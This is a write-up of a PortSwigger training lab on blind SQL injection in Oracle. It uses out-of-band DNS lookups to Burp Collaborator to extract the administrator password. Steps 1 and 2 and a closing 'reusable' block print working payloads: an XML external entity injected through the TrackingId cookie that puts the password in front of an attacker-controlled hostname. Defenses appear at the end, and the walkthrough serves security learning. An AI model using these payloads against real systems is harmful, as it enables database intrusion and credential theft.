# Blind SQL injection with out-of-band data exfiltration

**Lab:** PortSwigger Web Security Academy, *SQL injection: blind, out-of-band data exfiltration* (Practitioner)  
**Database:** Oracle  
**Injection point:** the `TrackingId` cookie  
**Goal:** read the `administrator` password out of the database and log in as them.  
**Solved:** Dec 19, 2026

> Authorized PortSwigger training lab. The lab instance URL, the Collaborator
> subdomains, and the extracted password are randomized per session and expire,
> so none of it is a real secret.

---

## What's actually going on here

This is the sequel to my
[out-of-band interaction writeup](blind-sqli-oob-interaction.md), where I proved
I could make an Oracle database do a DNS lookup to a server I control. Same async `TrackingId`
query, same no in-band feedback, same Oracle XML trick to force a lookup to Burp
Collaborator.

Last time the lookup *firing* was the whole point. It proved the injection
existed. This time the lookup has to carry something: the administrator's
password. The move is to make that password part of the hostname the database
looks up, so it comes back to me inside the lookup itself.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="images/oob-exfil-flow-dark.svg">
  <img alt="Carrying the password out over DNS. The injection joins two pieces with a double pipe: the SELECT that returns the data, and my own domain after it, forming a hostname like <password>.YOUR-ID.oastify.com. Oracle looks that hostname up, Burp Collaborator logs the full name including the password, and I log in as administrator." src="images/oob-exfil-flow-light.svg">
</picture>

---

## Step 1. Re-confirm the out-of-band channel

Nothing new here, so I kept it short. Grab a fresh Collaborator subdomain, drop
last lab's detection payload into the `TrackingId` cookie, send it against a page
that returns 200 (a `/filter?category=...` request, not the `/my-account`
redirect that skips the tracking query), and watch for a DNS hit in the
Collaborator tab.

```
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY %25 remote SYSTEM "http://YOUR-ID.oastify.com/"> %25remote%3b]>'),'/l') FROM dual--
```

A row with **Type: DNS** and my subdomain means the channel is live. Now I make
it carry data.

---

## Step 2. Smuggle the password into the hostname

The key idea: Burp Collaborator is the nameserver for my *entire* subdomain. So
any hostname that ends in my `...oastify.com` address gets its DNS lookup routed
up to Collaborator, and Collaborator logs the **whole** hostname that was looked
up, including anything I glued onto the front.

DNS reads right to left. The `oastify.com` part is the delivery address that gets
the lookup to Collaborator. Everything to the left of it is just extra labels
that ride along for free, and Collaborator sees all of them. So if I can make the
database look up:

```
<password>.YOUR-ID.oastify.com
```

then the password shows up in my Collaborator log as the leading label. The
exfiltration is nothing more than putting the secret where the subdomain goes.

To build that hostname I concatenate a subquery for the password onto the front
of my Collaborator domain, using Oracle's `||` string operator:

```
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY %25 remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.YOUR-ID.oastify.com/"> %25remote%3b]>'),'/l') FROM dual--
```

The only change from the detection payload is the URL inside the external entity.
Instead of a fixed `http://YOUR-ID.oastify.com/`, the hostname is now three
pieces glued together:

| Piece | What it is |
|---|---|
| `http://` | literal start of the URL |
| `'\|\|(SELECT password FROM users WHERE username='administrator')\|\|'` | close the string, concatenate the password, reopen the string |
| `.YOUR-ID.oastify.com/` | my full Collaborator domain, so DNS routes the lookup home |

When Oracle resolves the external entity, it looks up
`<password>.YOUR-ID.oastify.com`, and that lookup walks up to Collaborator with the
password sitting on the front.

(The `%25` and `%3b` encoding is the same cookie-transport fix from the last lab:
literal `%` goes as `%25`, and the `;` in `%remote;` goes as `%3b` so the cookie
header doesn't treat it as a delimiter.)

![The exfiltration payload in the TrackingId cookie, sent in Burp Repeater](images/oob-exfil-request.png)

---

## Step 3. Fire it and read the password off Collaborator

Send the request, poll Collaborator, and a DNS interaction comes in. The domain
name in the interaction detail is `<password>.YOUR-ID.oastify.com`. The leading
label is the administrator's password, pulled straight out of the `users` table
and handed to me over DNS.

![DNS interaction in Collaborator with the password as the leading label (redacted)](images/oob-exfil-collaborator.png)

Mine started `m0n1` and ended `bc6n`.

---

## Step 4. Log in and solve

Take the leading label from the Collaborator entry, go to the login page, and
sign in as `administrator` with it, and the lab is **Solved**.

![Lab solved, logged in as administrator](images/oob-exfil-solved.png)

---

## Mistakes I actually made

**I put the password on the wrong end of the hostname.** My first build
concatenated the password *after* my full Collaborator domain, so it came out as
`YOUR-ID.oastify.com` + the password, instead of the password + `.YOUR-ID.oastify.com`.
That matters because exfiltration depends on the password being the **leading**
label, the leftmost piece of the hostname, where a subdomain goes. DNS reads
right to left: the `oastify.com` tail is what routes the lookup to Collaborator,
and only the labels in *front* of it ride along as data. With the password stuck
on the end instead of the front, it wasn't sitting where Collaborator reads the
subdomain, so it wasn't doing its job.

The fix was to flip the order: the password subquery goes *first*, right after
`http://`, and the complete `oastify.com` domain follows it. Once I thought of it
as "the secret is the subdomain, and the subdomain goes on the left," it stopped
being fiddly string-wrangling and started making sense. The domain is the
envelope that gets the lookup delivered to Collaborator; the password is what I
write on the front of the envelope.

---

## Reusable out-of-band exfiltration payload block

```sql
-- Oracle: exfiltrate a value as the leading DNS label (XML external entity via EXTRACTVALUE)
' UNION SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://'||(SELECT password FROM users WHERE username='administrator')||'.BURP-COLLABORATOR-ID/"> %remote;]>'),'/l') FROM dual--
```

- The data to steal goes **first**, concatenated with `||` onto the front of the
  Collaborator domain, so it lands as the leading subdomain label.
- In a cookie, encode literal `%` as `%25` and `;` as `%3b`.
- This reads one value per lookup. For a longer secret or multiple rows you'd
  concatenate more into the label or fire one lookup per value.

---

## How you defend against it

- **Parameterized queries.** Same root fix as every injection: the cookie value
  is sent as data, never parsed as SQL, so there's no subquery to smuggle into a
  hostname in the first place.
- **Egress filtering.** The whole exfiltration channel depends on the database
  being able to make outbound DNS and network requests. A database server
  shouldn't be initiating arbitrary outbound connections, so locking that down
  closes the channel even if the injection exists.
- **Least privilege and patching.** The app's database account shouldn't be able
  to read the `users` table or reach Oracle's XML entity resolution, and a
  patched engine closes known out-of-band tricks.

What stuck with me: the detection lab proved the bug was *there*, but this one
proved it was *serious*. The same invisible, no-feedback injection that looked
like a curiosity turns out to hand over the admin password through a channel the
app never shows you. "No visible difference in the response" really does not mean
"safe."
